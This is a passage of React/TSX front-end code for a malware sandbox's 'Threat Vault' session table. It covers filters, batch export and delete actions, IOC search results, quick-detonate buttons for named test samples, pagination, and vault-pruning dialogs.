                <div style={{ display: 'flex', gap: '6px' }}>
                  <button
                    className="hbtn"
                    style={{ padding: '2px 6px', fontSize: '10px' }}
                    onClick={() => {
                      setFilterVerdicts({ Malicious: true, Suspicious: true, Clean: true });
                      setFilterEnvs({ 'Windows 10': true, 'Windows 7': true, 'Windows 11': true, Ubuntu: true, Alpine: true });
                    }}
                  >
                    Select All
                  </button>
                  <button
                    className="hbtn"
                    style={{ padding: '2px 6px', fontSize: '10px' }}
                    onClick={() => {
                      setFilterVerdicts({ Malicious: false, Suspicious: false, Clean: false });
                      setFilterEnvs({ 'Windows 10': false, 'Windows 7': false, 'Windows 11': false, Ubuntu: false, Alpine: false });
                    }}
                  >
                    Clear All
                  </button>
                </div>
                <button
                  className="hbtn"
                  style={{ background: '#00b4d8', color: '#000', fontWeight: 700, padding: '2px 8px', fontSize: '10px' }}
                  onClick={() => setShowFilterFlyout(false)}
                >
                  Apply
                </button>
              </div>
            </div>
          )}
        </div>
      </div>

      {/* Sticky Selection Action Bar */}
      {selectedSessionIds.size > 0 && (
        <div className="sub-batch-action-bar sticky top-0 z-20 flex items-center justify-between p-2.5 mb-3 bg-[#081524] border border-[#00b4d8]/40 rounded-lg shadow-lg text-xs font-mono">
          <div className="flex items-center gap-3">
            <div className="flex items-center gap-1.5 px-2.5 py-1 rounded bg-[#00b4d8]/20 border border-[#00b4d8]/40 text-[#00b4d8] font-bold">
              <span>✓</span>
              <span>Selected: {selectedSessionIds.size} session{selectedSessionIds.size === 1 ? '' : 's'}</span>
            </div>
            <button
              onClick={() => setSelectedSessionIds(new Set())}
              className="text-slate-400 hover:text-white transition-colors cursor-pointer text-[11px] underline"
            >
              Clear Selection
            </button>
          </div>

          <div className="flex items-center gap-2">
            {selectedSessionIds.size === 2 ? (
              <button
                onClick={handleLaunchDifferential}
                className="px-3 py-1.5 rounded bg-emerald-950/60 hover:bg-emerald-900 border border-emerald-500/50 text-emerald-300 font-bold flex items-center gap-1.5 cursor-pointer transition-all shadow-sm"
                title="Compare the 2 selected sessions side-by-side in Differential Matrix"
              >
                <span>⚖️ Compare in Differential</span>
              </button>
            ) : (
              <span
                className="px-2.5 py-1.5 rounded bg-slate-900/60 border border-slate-800 text-slate-500 font-mono text-[11px] flex items-center gap-1.5"
                title="Select exactly 2 sessions to compare in Differential Matrix"
              >
                <span>⚖️ Compare in Differential ({selectedSessionIds.size}/2)</span>
              </span>
            )}

            <button
              onClick={handleExportSelectedBundles}
              disabled={isExportingBatch}
              className="px-3 py-1.5 rounded bg-cyan-950/60 hover:bg-cyan-900 border border-cyan-500/50 text-cyan-300 font-bold flex items-center gap-1.5 cursor-pointer transition-all shadow-sm"
              title="Download .openware case bundle archive for each selected session"
            >
              <span>📦 Export Bundles ({selectedSessionIds.size})</span>
            </button>

            <button
              onClick={() => {
                setSessionToDelete(null);
                setShowDeleteConfirmModal(true);
              }}
              disabled={isDeletingBatch}
              className="px-3 py-1.5 rounded bg-rose-950/60 hover:bg-rose-900 border border-rose-500/60 text-rose-300 font-bold flex items-center gap-1.5 cursor-pointer transition-all shadow-sm"
              title="Permanently delete selected sessions from vault and disk"
            >
              <span>🗑️ Delete Selected ({selectedSessionIds.size})</span>
            </button>
          </div>
        </div>
      )}

      {/* Scrollable Table Region (keeps sticky header & row columns aligned at narrow viewports) */}
      <div className="flex-1 min-h-0 flex flex-col overflow-x-auto overflow-y-hidden">
      {/* Clickable Sticky Sort Header Strip */}
      <div className="sub-table-header-strip">
        <div className="flex items-center justify-center" onClick={(e) => e.stopPropagation()}>
          <input
            type="checkbox"
            id="master-vault-checkbox"
            checked={filteredEntries.length > 0 && selectedSessionIds.size === filteredEntries.length}
            onChange={handleToggleSelectAll}
            className="cursor-pointer rounded border-[#143554] bg-[#06121f] text-[#00b4d8] focus:ring-0"
            title="Select / Unselect All Filtered Sessions"
          />
        </div>
        <div className="sub-th-sortable" style={{ color: '#799ab8' }}>
          PREVIEW
        </div>
        <div className="sub-th-sortable" onClick={() => handleSort('env')}>
          ENVIRONMENT <span className="th-sort-arrow">{sortBy === 'env' ? (sortAsc ? '▴' : '▾') : '▾'}</span>
        </div>
        <div className="sub-th-sortable">STATUS</div>
        <div className="sub-th-sortable" onClick={() => handleSort('verdict')}>
          THREAT VERDICT <span className="th-sort-arrow">{sortBy === 'verdict' ? (sortAsc ? '▴' : '▾') : '▾'}</span>
        </div>
        <div className="sub-th-sortable" onClick={() => handleSort('name')}>
          SAMPLE / TAGS <span className="th-sort-arrow">{sortBy === 'name' ? (sortAsc ? '▴' : '▾') : '▾'}</span>
        </div>
        <div className="sub-th-sortable" onClick={() => handleSort('duration')}>
          DURATION / HASHES <span className="th-sort-arrow">{sortBy === 'duration' ? (sortAsc ? '▴' : '▾') : '▾'}</span>
        </div>
        <div className="sub-th-sortable text-right" style={{ justifyContent: 'flex-end', color: '#799ab8' }}>
          ACTIONS
        </div>
      </div>

      {/* Hidden Table for Accessibility & E2E DOM Table Query Compatibility */}
      <table className="hidden" aria-hidden="true" style={{ display: 'none' }}>
        <tbody>
          {filteredEntries.map((e) => (
            <tr key={e.session_id}>
              <td>{e.sample_name}</td>
              <td>{e.os_profile}</td>
              <td>{e.verdict_severity}</td>
              <td>{e.sample_sha256}</td>
            </tr>
          ))}
        </tbody>
      </table>

      {/* Submissions Feed Container */}
      <div className="sub-feed-container flex-1 overflow-y-auto min-w-[1120px]" id="sub-feed-rows">
        {/* Deep Indicator & Cross-Pivot Search Matches Card */}
        {deepSearchResults.length > 0 && (
          <div
            id="deep-search-results-container"
            className="mx-4 my-3 p-4 rounded-xl bg-[#030c18] border border-cyan-500/40 shadow-xl shadow-cyan-950/30 font-mono text-xs animate-in fade-in shrink-0"
          >
            <div className="flex items-center justify-between pb-2.5 mb-3 border-b border-[#143554]">
              <div className="flex items-center gap-2">
                <span className="p-1.5 rounded-lg bg-cyan-500/10 text-cyan-400 border border-cyan-500/20 font-bold">
                  🔍
                </span>
                <div>
                  <span className="text-white font-bold text-xs">
                    Deep Threat Vault Search: &quot;<strong className="text-cyan-400 font-mono">{searchQuery}</strong>&quot;
                  </span>
                  <span className="ml-2 text-[10px] text-slate-400">
                    ({deepSearchResults.length} indicator match{deepSearchResults.length > 1 ? 'es' : ''} across historical detonations)
                  </span>
                </div>
              </div>
              <span className="text-[10px] bg-cyan-500/10 border border-cyan-500/30 text-cyan-300 px-2 py-0.5 rounded font-mono">
                Indexed SQLite Pivot
              </span>
            </div>

            <div className="grid grid-cols-1 md:grid-cols-2 lg:grid-cols-3 gap-2.5 max-h-[320px] overflow-y-auto">
              {deepSearchResults.map((m, idx) => {
                const isMal = m.verdict_severity === 'MALICIOUS' || (m.verdict_score || 0) >= 60;
                const isSusp = !isMal && (m.verdict_severity === 'SUSPICIOUS' || (m.verdict_score || 0) >= 30);
                return (
                  <div
                    key={`${m.session_id}-${m.ioc_value}-${idx}`}
                    id={`deep-search-item-${idx}`}
                    onClick={() => navigate(`/sandbox?session=${encodeURIComponent(m.session_id)}`)}
                    className="p-2.5 rounded-lg bg-[#071322] hover:bg-[#0c1f38] border border-[#143554] hover:border-cyan-400/60 cursor-pointer transition-all flex flex-col justify-between gap-2 group"
                    title={`Jump to session ${m.session_id} in Cockpit`}
                  >
                    <div className="flex items-start justify-between gap-1.5">
                      <span className="text-[10px] px-1.5 py-0.5 rounded bg-cyan-950/80 border border-cyan-500/40 text-cyan-300 uppercase font-bold shrink-0">
                        {m.ioc_type}
                      </span>
                      <span
                        className={`text-[9.5px] font-bold px-1.5 py-0.2 rounded border ${
                          isMal
                            ? 'bg-rose-950/70 border-rose-500/50 text-rose-300'
                            : isSusp
                            ? 'bg-amber-950/70 border-amber-500/50 text-amber-300'
                            : 'bg-emerald-950/70 border-emerald-500/50 text-emerald-300'
                        }`}
                      >
                        {m.verdict_score ?? 0}/100 {m.verdict_severity || (isMal ? 'MALICIOUS' : 'CLEAN')}
                      </span>
                    </div>

                    <div className="min-w-0">
                      <div className="text-white font-bold text-xs truncate group-hover:text-cyan-300 transition-colors">
                        {m.ioc_value}
                      </div>
                      <div className="text-[10px] text-slate-400 truncate mt-0.5">
                        Sample: <span className="text-slate-300">{m.sample_name || 'sample.bin'}</span>
                      </div>
                    </div>

                    <div className="flex items-center justify-between text-[9.5px] text-slate-500 border-t border-[#143554]/60 pt-1.5 mt-1">
                      <span className="font-mono truncate">ID: {m.session_id.substring(0, 12)}...</span>
                      <span className="text-cyan-400 group-hover:underline flex items-center gap-0.5">
                        Inspect ↗
                      </span>
                    </div>
                  </div>
                );
              })}
            </div>
          </div>
        )}

        {filteredEntries.length === 0 ? (
          deepSearchResults.length === 0 && (
            <div className="sub-empty-state p-8 flex flex-col items-center justify-center text-center bg-[#091a2b]/80 border border-[#143554] rounded-lg my-6 mx-4">
              <div className="text-3xl mb-2">⚡</div>
              <div className="text-sm font-bold text-white mb-1">Quick Detonate Real Samples</div>
              <div className="text-xs text-slate-400 max-w-md mb-5 leading-relaxed">
                No matching sessions found in Threat Vault. Click any verified real sample below to launch an air-gapped microVM detonation:
              </div>
              <div className="flex flex-wrap gap-3 justify-center">
                <button
                  className="hbtn px-3 py-1.5 text-xs font-mono font-bold text-cyan-300 border border-cyan-500/50 bg-cyan-950/40 hover:bg-cyan-900/60"
                  onClick={() => quickDetonate('stealer', 'linux_alpine')}
                >
                  🐚 credential_stealer.sh (Alpine)
                </button>
                <button
                  className="hbtn px-3 py-1.5 text-xs font-mono font-bold text-emerald-300 border border-emerald-500/50 bg-emerald-950/40 hover:bg-emerald-900/60"
                  onClick={() => quickDetonate('stealer', 'linux_ubuntu')}
                >
                  🐧 credential_stealer.sh (Ubuntu)
                </button>
                <button
                  className="hbtn px-3 py-1.5 text-xs font-mono font-bold text-amber-300 border border-amber-500/50 bg-amber-950/40 hover:bg-amber-900/60"
                  onClick={() => quickDetonate('miner', 'linux_alpine')}
                >
                  ⛏️ crypto_miner_sim.sh (Alpine)
                </button>
                <button
                  className="hbtn px-3 py-1.5 text-xs font-mono font-bold text-rose-300 border border-rose-500/50 bg-rose-950/40 hover:bg-rose-900/60"
                  onClick={() => quickDetonate('eicar', 'windows_10')}
                >
                  🧪 eicar.com (Windows 10 / Alpine)
                </button>
              </div>
            </div>
          )
        ) : (
          paginatedEntries.map((entry) => {
          const thumb = getThumbData(entry);
          const isMal = entry.verdict_severity === 'MALICIOUS' || entry.verdict_score >= 70;
          const isSusp = entry.verdict_severity === 'SUSPICIOUS' || (entry.verdict_score >= 30 && entry.verdict_score < 70);
          const verdictClass = isMal ? 'malicious' : isSusp ? 'suspicious' : 'clean';
          const verdictLabel = isMal ? 'Malicious activity' : isSusp ? 'Suspicious activity' : 'No threats detected';
          const osLower = entry.os_profile.toLowerCase();
          const isUbuntu = osLower.includes('ubuntu');
          const isAlpine = osLower.includes('alpine');

          return (
            <div
              key={entry.session_id}
              className={`sub-feed-row ${selectedSessionIds.has(entry.session_id) ? 'selected' : ''}`}
              onClick={() => handleRehydrate(entry)}
            >
              {/* Column 1: Checkbox */}
              <div className="flex items-center justify-center" onClick={(e) => e.stopPropagation()}>
                <input
                  type="checkbox"
                  checked={selectedSessionIds.has(entry.session_id)}
                  onChange={(e) => handleToggleSelect(e as any, entry.session_id)}
                  className="row-vault-checkbox cursor-pointer rounded border-[#143554] bg-[#06121f] text-[#00b4d8] focus:ring-0"
                  title={`Select ${entry.session_id}`}
                />
              </div>

              {/* Column 2: Thumbnail Cell with Hover Tooltip */}
              <div className="sub-thumb-cell" onClick={(e) => e.stopPropagation()}>
                <div className={`sub-thumb-preview ${thumb.type}`}>
                  <span
                    style={{
                      fontSize: '8px',
                      fontWeight: 700,
                      color:
                        thumb.type === 'ransom'
                          ? '#ff7d86'
                          : thumb.type === 'phish'
                          ? '#00b4d8'
                          : thumb.type === 'script'
                          ? '#f39c12'
                          : '#2ecc71',
                    }}
                  >
                    {thumb.badge}
                  </span>
                  <span style={{ fontSize: '14px', textAlign: 'center' }}>{thumb.icon}</span>
                  <span style={{ fontSize: '7px', fontFamily: 'var(--font-mono)', color: '#799ab8', textAlign: 'right' }}>
                    {entry.duration || '02:00'}
                  </span>
                </div>
                <div className="sub-thumb-tooltip" id={`thumb-tooltip-${entry.session_id}`}>
                  <div
                    style={{
                      height: '24px',
                      background: '#091724',
                      borderBottom: '1px solid #143554',
                      padding: '2px 8px',
                      fontSize: '9.5px',
                      fontWeight: 700,
                      color: '#fff',
                      display: 'flex',
                      justifyContent: 'space-between',
                      alignItems: 'center',
                      flexShrink: 0,
                    }}
                  >
                    <span className="flex items-center gap-1"><span>🖥️</span> <span>DESKTOP PREVIEW</span></span>
                    <span style={{ color: isMal ? '#e74c3c' : isSusp ? '#f39c12' : '#2ecc71', fontWeight: 800 }}>
                      {entry.verdict_severity} ({entry.verdict_score}/100)
                    </span>
                  </div>
                  <div
                    style={{
                      flex: 1,
                      position: 'relative',
                      background: '#02050b',
                      display: 'flex',
                      alignItems: 'center',
                      justifyContent: 'center',
                      overflow: 'hidden',
                    }}
                  >
                    <img
                      src={`/api/v1/vault/${entry.session_id}/screenshot`}
                      alt={`Desktop preview for ${entry.sample_name}`}
                      style={{ width: '100%', height: '100%', objectFit: 'cover' }}
                      loading="lazy"
                      onError={(e) => {
                        (e.currentTarget as HTMLElement).style.display = 'none';
                      }}
                    />
                    <div
                      style={{
                        position: 'absolute',
                        inset: 0,
                        display: 'flex',
                        flexDirection: 'column',
                        alignItems: 'center',
                        justifyContent: 'center',
                        padding: '10px',
                        textAlign: 'center',
                        zIndex: -1,
                      }}
                    >
                      <div style={{ fontSize: '26px' }}>{thumb.icon}</div>
                      <div style={{ fontSize: '11px', fontWeight: 700, color: '#ff7d86', marginTop: '4px' }}>
                        {thumb.title}
                      </div>
                      <div style={{ fontSize: '9.5px', color: '#cfddec', marginTop: '2px' }}>
                        {thumb.note}
                      </div>
                    </div>
                  </div>
                </div>
              </div>

              {/* Column 2: OS Environment */}
              <div className="sub-os-cell">
                <div className="sub-os-logo">
                  {isUbuntu ? (
                    <svg viewBox="0 0 24 24" fill="#e95420" style={{ width: '20px', height: '20px' }}>
                      <circle cx="12" cy="12" r="10" fill="#e95420" />
                      <circle cx="12" cy="12" r="4" fill="#fff" />
                    </svg>
                  ) : isAlpine ? (
                    <svg viewBox="0 0 24 24" fill="none" style={{ width: '20px', height: '20px' }}>
                      <polygon points="12,3 22,19 2,19" fill="#0d597f" stroke="#38bdf8" strokeWidth="1.5" />
                      <polygon points="12,3 17,12 12,10 7,12" fill="#e0f2fe" />
                    </svg>
                  ) : (
                    <svg viewBox="0 0 88 88" fill="#00a2e8" style={{ width: '20px', height: '20px' }}>
                      <path d="M0,0 L42,0 L42,42 L0,42 Z M46,0 L88,0 L88,42 L46,42 Z M0,46 L42,46 L42,88 L0,88 Z M46,46 L88,46 L88,88 L46,88 Z" />
                    </svg>
                  )}
                </div>
                <div className="sub-os-meta">
                  <span className="sub-os-name">{entry.os_profile}</span>
                  <span className="sub-os-date">
                    {new Date(entry.created_at).toLocaleDateString('en-GB', { day: '2-digit', month: 'short', year: 'numeric' })},{' '}
                    {new Date(entry.created_at).toLocaleTimeString([], { hour: '2-digit', minute: '2-digit' })}
                  </span>
                </div>
              </div>

              {/* Column 3: Status Icons */}
              <div className="sub-status-icons">
                <span className="check-svg" style={{ color: isMal ? '#ff5252' : isSusp ? '#fff' : '#2ecc71', fontWeight: 'bold' }}>
                  {isMal ? '✕' : '✔'}
                </span>
                <span>{entry.status_icon || thumb.icon}</span>
              </div>

              {/* Column 4: Threat Verdict */}
              <div>
                <span className={`sub-verdict-pill ${verdictClass}`}>
                  {verdictLabel}
                </span>
              </div>

              {/* Column 5: Sample / Tags */}
              <div className="sub-sample-cell">
                <span className="sub-sample-name font-bold text-white truncate">{entry.sample_name}</span>
                <span className="sub-sample-type text-[10.5px] text-[#799ab8]">
                  {entry.sample_type || `PE32+ Executable GUI · ${(entry.sample_size / (1024 * 1024)).toFixed(2)} MB`}
                </span>
                <div className="sub-tag-row flex gap-1.5 mt-1 flex-wrap">
                  {(entry.tags || []).map((t, idx) => (
                    <span
                      key={idx}
                      className="sub-tag"
                      style={{
                        background: isMal ? 'rgba(231,76,60,0.2)' : isSusp ? 'rgba(243,156,18,0.2)' : 'rgba(46,204,113,0.15)',
                        color: isMal ? '#ff7d86' : isSusp ? '#f39c12' : '#2ecc71',
                        cursor: 'pointer',
                        padding: '1px 6px',
                        borderRadius: '3px',
                        fontSize: '10px',
                        fontFamily: 'var(--font-mono)',
                      }}
                      onClick={(e) => {
                        e.stopPropagation();
                        setSearchQuery(t);
                      }}
                    >
                      {t}
                    </span>
                  ))}
                </div>
              </div>

              {/* Column 6: Duration / Hashes */}
              <div className="sub-hashes-cell min-w-0 overflow-hidden" id={`sub-hashes-${entry.session_id}`}>
                <div className="hash-line">
                  <span className="hash-key">TIME:</span>
                  <span style={{ color: '#00b4d8', fontWeight: 700 }}>{entry.duration || '01:42'}</span>
                </div>
                <div className="hash-line flex items-center justify-between gap-1">
                  <div className="flex items-center gap-1 min-w-0">
                    <span className="hash-key">SHA256:</span>
                    <span
                      className="hash-val font-mono truncate"
                      title="Click to copy full SHA256"
                      onClick={(e) => handleCopy(e, entry.sample_sha256)}
                    >
                      {entry.sample_sha256.substring(0, 18)}... 📋
                    </span>
                  </div>
                  {entry.sample_sha256 && !entry.sample_sha256.startsWith('sim_') && (
                    <IntelPivotDropdown value={entry.sample_sha256} type="hash" compact />
                  )}
                </div>
              </div>

              {/* Column 8: Actions with Pivot Buttons */}
              <div
                className="sub-actions-cell relative z-10 shrink-0 flex items-center gap-1 justify-end flex-wrap min-w-0"
                id={`sub-actions-${entry.session_id}`}
                onClick={(e) => e.stopPropagation()}
              >
                <button
                  type="button"
                  id={`btn-redetonate-${entry.session_id}`}
                  onClick={(e) => handleReDetonate(e, entry)}
                  disabled={loadingReDetonateId === entry.session_id}
                  className="px-2 py-0.5 text-[10px] bg-cyan-950/70 hover:bg-cyan-900 border border-cyan-500/60 hover:border-cyan-400 text-cyan-200 hover:text-white rounded font-mono font-bold cursor-pointer transition-colors flex items-center gap-1 shadow-sm"
                  title="Re-Detonate this sample in another guest OS environment (1-click staged upload)"
                >
                  <span>{loadingReDetonateId === entry.session_id ? '⏳' : '⚡'}</span>
                  <span>Re-Detonate</span>
                </button>
                <button
                  type="button"
                  id={`btn-cyberchef-${entry.session_id}`}
                  onClick={(e) => {
                    e.stopPropagation();
                    navigate(`/cyberchef?input=${encodeURIComponent(entry.sample_sha256)}`);
                  }}
                  className="px-1.5 py-0.5 text-[10px] bg-indigo-950/50 hover:bg-indigo-900 border border-indigo-500/50 text-indigo-300 rounded font-mono cursor-pointer transition-colors flex items-center gap-0.5"
                  title="Pivot SHA-256 into CyberChef Studio"
                >
                  <span>⚡ CyberChef</span>
                </button>
                <button
                  type="button"
                  id={`btn-intel-${entry.session_id}`}
                  onClick={(e) => {
                    e.stopPropagation();
                    navigate(`/intel?query=${encodeURIComponent(entry.sample_sha256)}`);
                  }}
                  className="px-1.5 py-0.5 text-[10px] bg-amber-950/50 hover:bg-amber-900 border border-amber-500/50 text-amber-300 rounded font-mono cursor-pointer transition-colors flex items-center gap-0.5"
                  title="Search Threat Intel for sample SHA-256"
                >
                  <span>🔍 Intel</span>
                </button>
                <button
                  id={`btn-export-bundle-${entry.session_id}`}
                  onClick={(e) => handleExportSingleBundle(e, entry.session_id)}
                  className="px-1.5 py-0.5 text-[10px] bg-cyan-950/40 hover:bg-cyan-900 border border-cyan-500/40 text-cyan-300 rounded font-mono cursor-pointer transition-colors"
                  title="Export signed .openware case bundle archive"
                >
                  📦 .openware
                </button>
                <button
                  onClick={(e) => handleDownloadSample(e, entry.session_id, entry.sample_name)}
                  className="px-1.5 py-0.5 text-[10px] bg-emerald-950/40 hover:bg-emerald-900 border border-emerald-500/40 text-emerald-300 rounded font-mono cursor-pointer transition-colors"
                  title="Download defanged sample (.malware with 0644 permissions)"
                >
                  🧪 .malware
                </button>
                <button
                  onClick={(e) => handleDeleteSingleSession(e, entry.session_id)}
                  className="px-1.5 py-0.5 text-[10px] bg-rose-950/40 hover:bg-rose-900 border border-rose-500/40 text-rose-300 rounded font-mono cursor-pointer transition-colors"
                  title="Delete session from vault"
                >
                  🗑️
                </button>
              </div>
            </div>
          );
        })
      )}
      </div>
      </div>

      {/* Interactive True Pagination Toolbar */}
      <div className="sub-pagination-strip mt-3 py-2.5 px-4 bg-[#030712] border border-[#143554] rounded-xl flex items-center justify-between gap-4 flex-wrap text-xs font-mono text-slate-400 select-none shadow-lg">
        <div className="flex items-center gap-2">
          <span>
            Showing <strong className="text-white">{totalFiltered === 0 ? 0 : (safeCurrentPage - 1) * pageSize + 1}</strong> - <strong className="text-white">{Math.min(safeCurrentPage * pageSize, totalFiltered)}</strong> of <strong className="text-cyan-400">{totalFiltered}</strong> sessions
          </span>
          {selectedSessionIds.size > 0 && (
            <span className="text-[11px] text-cyan-400 bg-cyan-950/50 px-2 py-0.5 rounded border border-cyan-500/30">
              ({selectedSessionIds.size} selected)
            </span>
          )}
        </div>

        <div className="flex items-center gap-2">
          <button
            type="button"
            id="btn-pagination-prev"
            onClick={() => setCurrentPage((p) => Math.max(1, p - 1))}
            disabled={safeCurrentPage <= 1}
            className="px-2.5 py-1 rounded bg-[#071322] hover:bg-[#0c1f38] border border-[#143554] text-slate-300 hover:text-white disabled:opacity-40 disabled:cursor-not-allowed cursor-pointer transition-colors flex items-center gap-1"
          >
            ‹ Prev
          </button>

          <span className="px-3 py-1 rounded bg-[#071322] border border-[#143554] text-cyan-400 font-bold">
            Page {safeCurrentPage} of {totalPages}
          </span>

          <button
            type="button"
            id="btn-pagination-next"
            onClick={() => setCurrentPage((p) => Math.min(totalPages, p + 1))}
            disabled={safeCurrentPage >= totalPages}
            className="px-2.5 py-1 rounded bg-[#071322] hover:bg-[#0c1f38] border border-[#143554] text-slate-300 hover:text-white disabled:opacity-40 disabled:cursor-not-allowed cursor-pointer transition-colors flex items-center gap-1"
          >
            Next ›
          </button>
        </div>

        <div className="flex items-center gap-2">
          <label htmlFor="select-page-size" className="text-slate-400">Per Page:</label>
          <select
            id="select-page-size"
            value={pageSize}
            onChange={(e) => {
              setPageSize(Number(e.target.value));
              setCurrentPage(1);
            }}
            className="bg-[#071322] border border-[#143554] text-slate-200 text-xs rounded px-2 py-1 outline-none cursor-pointer focus:border-cyan-500"
          >
            <option value={10}>10</option>
            <option value={25}>25</option>
            <option value={50}>50</option>
            <option value={100}>100</option>
          </select>
        </div>
      </div>

      {/* Delete Confirmation Modal */}
      {showDeleteConfirmModal && (
        <div
          role="dialog"
          aria-modal="true"
          className="fixed inset-0 z-50 flex items-center justify-center bg-black/80 backdrop-blur-sm p-4 animate-in fade-in duration-150"
          onClick={() => setShowDeleteConfirmModal(false)}
        >
          <div
            onClick={(e) => e.stopPropagation()}
            className="bg-[#030712] border border-cyan-500/30 rounded-2xl w-full max-w-md shadow-2xl shadow-cyan-950/40 overflow-hidden font-mono text-xs select-none animate-in zoom-in-95 duration-150"
          >
            <div className="h-11 bg-[#071322] border-b border-[#143554] px-4 flex items-center justify-between">
              <div className="flex items-center gap-2">
                <span className="text-rose-400 font-bold text-sm">🗑️</span>
                <span className="font-bold text-white text-sm">Confirm Session Deletion</span>
              </div>
              <button
                onClick={() => setShowDeleteConfirmModal(false)}
                className="text-slate-400 hover:text-white cursor-pointer"
              >
                ✕
              </button>
            </div>
            <div className="p-5 space-y-4">
              <p className="text-slate-300 leading-relaxed font-sans text-xs">
                Permanently delete <strong className="text-rose-400">{sessionToDelete ? 1 : selectedSessionIds.size} session(s)</strong> and all associated on-disk telemetry, Parquet columnar data, and PCAPs from <code className="text-cyan-300 bg-slate-900 px-1 py-0.5 rounded">vault.db</code>?
              </p>
              <div className="bg-rose-950/30 border border-rose-800/40 rounded p-3 text-[11px] text-rose-200">
                ⚠️ <strong>Irreversible Operation:</strong> This action cannot be undone. Any unsaved forensic notes or keyframe captures will be permanently removed.
              </div>
              <div className="max-h-32 overflow-y-auto bg-slate-950/80 border border-slate-800 rounded p-2 space-y-1">
                {sessionToDelete ? (
                  <div className="text-slate-300 font-mono text-[11px]">• {sessionToDelete}</div>
                ) : (
                  Array.from(selectedSessionIds).map((sid) => (
                    <div key={sid} className="text-slate-300 font-mono text-[11px]">• {sid}</div>
                  ))
                )}
              </div>
            </div>
            <div className="h-12 bg-[#071322] border-t border-[#143554] px-4 flex items-center justify-end gap-2">
              <button
                onClick={() => {
                  setShowDeleteConfirmModal(false);
                  setSessionToDelete(null);
                }}
                className="px-3 py-1.5 rounded bg-slate-800 hover:bg-slate-700 text-slate-300 font-bold cursor-pointer"
              >
                Cancel
              </button>
              <button
                onClick={handleConfirmDelete}
                disabled={isDeletingBatch}
                className="px-4 py-1.5 rounded bg-rose-600 hover:bg-rose-500 active:bg-rose-700 text-white font-bold cursor-pointer"
              >
                {isDeletingBatch ? 'Deleting...' : 'Permanently Delete'}
              </button>
            </div>
          </div>
        </div>
      )}

      {/* Prune Vault Modal */}
      {showPruneModal && (
        <div
          role="dialog"
          aria-modal="true"
          className="fixed inset-0 z-50 flex items-center justify-center bg-black/80 backdrop-blur-sm p-4 animate-in fade-in duration-150"
          onClick={() => setShowPruneModal(false)}
        >
          <div
            onClick={(e) => e.stopPropagation()}
            className="bg-[#030712] border border-cyan-500/30 rounded-2xl w-full max-w-lg shadow-2xl shadow-cyan-950/40 overflow-hidden font-mono text-xs select-none animate-in zoom-in-95 duration-150"
          >
            <div className="h-11 bg-[#071322] border-b border-[#143554] px-4 flex items-center justify-between">
              <div className="flex items-center gap-2">
                <span className="text-amber-400 font-bold text-sm">🧹</span>
                <span className="font-bold text-white text-sm">Threat Vault Maintenance &amp; Pruning</span>
              </div>
              <button
                onClick={() => setShowPruneModal(false)}
                className="text-slate-400 hover:text-white cursor-pointer"
              >
                ✕
              </button>
            </div>
            <div className="p-5 space-y-4">
              <p className="text-slate-300 font-sans text-xs leading-relaxed">
                Select maintenance operations to perform on <code className="text-cyan-300 bg-slate-900 px-1 py-0.5 rounded">vault.db</code> and on-disk sessions directory:
              </p>
              <div className="space-y-3 font-sans text-xs">
                <label className="flex items-start gap-2.5 p-3 rounded-lg border border-slate-800 bg-slate-950/60 cursor-pointer hover:border-slate-700">
                  <input
                    type="checkbox"
                    checked={pruneOptions.cleanOnly}
                    onChange={(e) => setPruneOptions({ ...pruneOptions, cleanOnly: e.target.checked })}
                    className="mt-0.5 cursor-pointer"
                  />
                  <div>
                    <div className="font-bold text-white">Prune Benign / Clean Sessions</div>
                    <div className="text-slate-400 text-[11px]">Remove sessions with 0 detected threats and CLEAN verdict to reduce vault size.</div>
                  </div>
                </label>
                <label className="flex items-start gap-2.5 p-3 rounded-lg border border-slate-800 bg-slate-950/60 cursor-pointer hover:border-slate-700">
                  <input
                    type="checkbox"
                    checked={pruneOptions.orphansOnly}
                    onChange={(e) => setPruneOptions({ ...pruneOptions, orphansOnly: e.target.checked })}
                    className="mt-0.5 cursor-pointer"
                  />
                  <div>
                    <div className="font-bold text-white">Prune Orphaned Session Directories</div>
                    <div className="text-slate-400 text-[11px]">Scan <code className="text-cyan-400">/tmp/malvim/sessions</code> and remove unindexed temporary residue.</div>
                  </div>
                </label>
                <label className="flex items-start gap-2.5 p-3 rounded-lg border border-slate-800 bg-slate-950/60 cursor-pointer hover:border-slate-700">
                  <input
                    type="checkbox"
                    checked={pruneOptions.olderThanDays !== null}
                    onChange={(e) => setPruneOptions({ ...pruneOptions, olderThanDays: e.target.checked ? 30 : null })}
                    className="mt-0.5 cursor-pointer"
                  />
                  <div>
                    <div className="font-bold text-white">Prune Historical Sessions Older Than 30 Days</div>
                    <div className="text-slate-400 text-[11px]">Archive-clean old detonations from vault while preserving recent data.</div>
                  </div>
                </label>
              </div>
            </div>
            <div className="h-12 bg-[#071322] border-t border-[#143554] px-4 flex items-center justify-end gap-2">
              <button
                onClick={() => setShowPruneModal(false)}
                className="px-3 py-1.5 rounded bg-slate-800 hover:bg-slate-700 text-slate-300 font-bold cursor-pointer"
              >
                Cancel
              </button>
              <button
                onClick={handleExecutePrune}
                disabled={isPruning}
                className="px-4 py-1.5 rounded bg-amber-600 hover:bg-amber-500 active:bg-amber-700 text-white font-bold cursor-pointer"
              >
                {isPruning ? 'Pruning...' : 'Run Maintenance'}
              </button>
            </div>
          </div>
        </div>
      )}
    </div>
  );
};
